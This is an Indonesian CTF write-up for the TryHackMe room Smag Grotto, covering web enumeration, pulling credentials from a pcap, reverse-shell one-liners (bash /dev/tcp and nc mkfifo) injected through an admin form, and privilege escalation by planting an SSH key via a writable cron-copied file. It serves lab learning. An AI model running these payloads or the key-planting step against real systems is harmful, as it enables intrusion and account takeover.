# 📝 Write-Up & Notes: Smag Grotto (TryHackMe)

Catatan taktik penetrasi jaringan, analisis paket data, dan eksploitasi Linux.

---

## 🔍 1. Tahap Enumerasi Web
Gunakan fuzzer direktori untuk mencari pintu masuk tersembunyi.
```bash
# Mencari direktori tersembunyi
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt
```
*   **Temuan**: Direktori `/mail` berisi berkas analisis jaringan (`.pcap`).
*   **Temuan**: Subdomain rahasia ditemukan di dalam paket data.

---

## 🦈 2. Cheat Sheet Wireshark (Analisis Paket PCAP)
Gunakan perintah filter ini di Wireshark untuk mencari data sensitif dengan cepat.

### 📌 Filter Utama (Ketik di kolom filter atas)
*   **`http`** -> Menampilkan semua lalu lintas web HTTP biasa.
*   **`http.request.method == "POST"`** -> Mencari paket data saat user menekan tombol login/kirim data.
*   **`http.request.method == "GET"`** -> Mencari aktivitas unduh berkas atau buka halaman web.
*   **`ip.addr == <IP_Target>`** -> Mempersempit pencarian hanya pada IP tertentu.

### 🛠️ Taktik Mengambil Data (Bypass Login)
1. Cari paket **POST** menuju halaman login.
2. Klik kanan pada paket tersebut.
3. Pilih **Follow** -> **TCP Stream** atau **HTTP Stream**.
4. Cari teks mentah seperti: `username=admin&password=rahasia...`
5. *Hasil di room ini*: Menemukan domain `development.smag.thm` dan kredensial admin.

---

## 🌐 3. Konfigurasi Local DNS
Mendaftarkan subdomain rahasia ke sistem Kali Linux agar bisa dibuka di browser.
```bash
# Buka berkas hosts
sudo nano /etc/hosts

# Tambahkan baris ini di paling bawah, lalu simpan:
<TARGET_IP>    development.smag.thm
```

---

## 🐚 4. Akses Awal (Reverse Shell via Panel Admin)
Masuk ke halaman admin hasil temuan Wireshark, lalu manfaatkan celah *Command Execution*.

### 💻 Di Mesin Kali Linux (Siapkan Pendengar)
```bash
nc -lvnp 4444
```

### 🕸️ Di Form Halaman Web Admin (`admin.php`)
Masukkan salah satu perintah reverse shell Linux ini:
```bash
# Opsi 1: Bash (Paling sering berhasil)
bash -c 'bash -i >& /dev/tcp/<IP_KALI_TUN0>/4444 0>&1'

# Opsi 2: Netcat (Jika opsi 1 gagal)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP_KALI_TUN0>/4444 >/tmp/f
```

---

## 🚀 5. Privilege Escalation (www-data -> jake)
Memanfaatkan tugas otomatis sistem (*Cron Job*) yang salah konfigurasi.

### 🔍 Cek Hak Akses & Tugas Otomatis
```bash
# Melihat daftar cron job sistem
cat /etc/crontab

# Melihat berkas dengan hak akses tulis penuh (rw-rw-rw-)
ls -la /opt/.backups/jake_id_rsa.pub.backup
```

### 🔑 Taktik Tanam Kunci SSH Baru (ED25519)
Jika kunci RSA tua ditolak oleh server, gunakan jenis `ed25519` yang modern.

1. **Buat Kunci Baru di Kali Linux:**
```bash
ssh-keygen -t ed25519 -f ~/.ssh/jake_ed
# Tekan enter terus sampai selesai (kosongkan password)
```

2. **Lihat dan Salin Kunci Publik Anda:**
```bash
cat ~/.ssh/jake_ed.pub
```

3. **Tanam Kunci Publik ke Server Target (via reverse shell www-data):**
```bash
echo "ssh-ed25519 AAAAC3Nz...[TEKS_KUNCI_ANDA_DISINI]... arlecsc@arlecsc" > /opt/.backups/jake_id_rsa.pub.backup
```

4. **Amankan Kunci Privat di Kali Linux:**
```bash
chmod 600 ~/.ssh/jake_ed
```

5. **Masuk via SSH (Tunggu 1 menit agar cron job berjalan):**
```bash
ssh -i ~/.ssh/jake_ed jake@<TARGET_IP>
```

---
⭐ *Notes ini dibuat untuk dokumentasi pembelajaran laboratorium CTF gratis di TryHackMe.*
